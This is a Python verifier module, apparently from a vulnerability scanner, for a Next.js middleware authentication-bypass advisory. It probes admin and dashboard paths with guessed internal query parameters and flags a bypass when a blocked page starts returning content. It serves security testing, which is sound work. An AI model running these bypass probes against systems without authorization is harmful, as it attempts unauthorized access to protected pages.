"""GHSA-492v-c6pp-mqqv / CVE-2026-44574 — Next.js middleware bypass via
dynamic route parameter injection.

Affected: next >=15.4.0 <15.5.16, >=16.0.0 <16.2.5.
Patched:  15.5.16, 16.2.5.

Per advisory: "specially crafted query parameters can alter the dynamic
route value seen by the page while leaving the visible path unchanged".

The exact parameter name is not disclosed in the advisory. Public PoCs
have not surfaced at the time of writing — known candidates include
`__nextDefaultLocale`, `__nextDynamic`, internal `nxtP*`-prefixed params,
or `__nextRsc`. Our active probe tries a few of these against
likely-protected paths; if none fire we fall back to version
fingerprinting.
"""
from __future__ import annotations

import asyncio
from typing import Optional

from .base import (
    Result,
    VersionBasedVerifier,
    build_http_request,
    parse_headers,
    parse_status_line,
    raw_send,
    response_body,
)


DEFAULT_PROTECTED_PATHS = [
    "/admin", "/admin/", "/admin/users",
    "/dashboard", "/dashboard/",
    "/account", "/settings",
]

# Candidate query-parameter injections to attempt. The advisory says
# "internal route-parameter normalization" — these are the kinds of
# parameter names Next.js uses internally for routing.
PARAM_INJECTIONS = [
    "__nextDefaultLocale=en",
    "__nextLocale=en",
    "__nextRsc=1",
    "__nextDynamic=1",
    "nxtPslug=admin",
    "nxtPid=admin",
    "nxtPparam=admin",
]


def _baseline_is_blocked(resp: str) -> bool:
    status, _ = parse_status_line(resp)
    if status in (401, 403):
        return True
    if status in (301, 302, 303, 307, 308):
        loc = parse_headers(resp).get("location", "").lower()
        return any(k in loc for k in ("login", "signin", "auth", "sso"))
    return False


def _bypass_looks_real(probe_resp: str, baseline_resp: str) -> tuple[bool, str]:
    status, _ = parse_status_line(probe_resp)
    if status not in (200, 206):
        return False, f"variant status {status}"
    body = response_body(probe_resp)
    base_body = response_body(baseline_resp)
    if len(body) < 32:
        return False, f"body too short ({len(body)})"
    if abs(len(body) - len(base_body)) < 32:
        return False, "body size matches baseline"
    return True, f"200 OK, {len(body)} bytes vs baseline {len(base_body)}"


class Verifier(VersionBasedVerifier):
    GHSA_ID = "GHSA-492v-c6pp-mqqv"
    CVE = "CVE-2026-44574"
    TITLE = "Middleware bypass through dynamic route parameter injection"
    KIND = "auth_bypass"
    AFFECTED = ">=15.4.0 <15.5.16, >=16.0.0 <16.2.5"
    PATCHED = "15.5.16, 16.2.5"

    def __init__(self, *args, probe_path: Optional[str] = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.probe_path_override = probe_path

    def active_probe(self, target, host, port, is_tls, host_header):
        paths = ([self.probe_path_override]
                 if self.probe_path_override
                 else list(DEFAULT_PROTECTED_PATHS))

        async def _send(path: str):
            payload = build_http_request("GET", path, host_header)
            resp, _ = await raw_send(host, port, is_tls, payload,
                                     self.timeout, self.insecure)
            return resp

        async def _run():
            for path in paths:
                baseline = await _send(path)
                if not _baseline_is_blocked(baseline):
                    continue
                for inj in PARAM_INJECTIONS:
                    sep = "&" if "?" in path else "?"
                    var = f"{path}{sep}{inj}"
                    resp = await _send(var)
                    ok, why = _bypass_looks_real(resp, baseline)
                    if ok:
                        return {
                            "path": path,
                            "injection": inj,
                            "var_path": var,
                            "baseline_status": parse_status_line(baseline)[0],
                            "bypass_status": parse_status_line(resp)[0],
                            "why": why,
                        }
            return None

        try:
            hit = asyncio.run(_run())
        except Exception:
            return None
        if hit:
            return Result.vulnerable(
                self.GHSA_ID, self.CVE, target,
                evidence=(f"injection '{hit['injection']}' on {hit['path']}: "
                          f"{hit['baseline_status']}→{hit['bypass_status']} "
                          f"— {hit['why']}"),
                impact_confirmed=True,
                confidence="firm",
                extras=hit,
            )
        return None
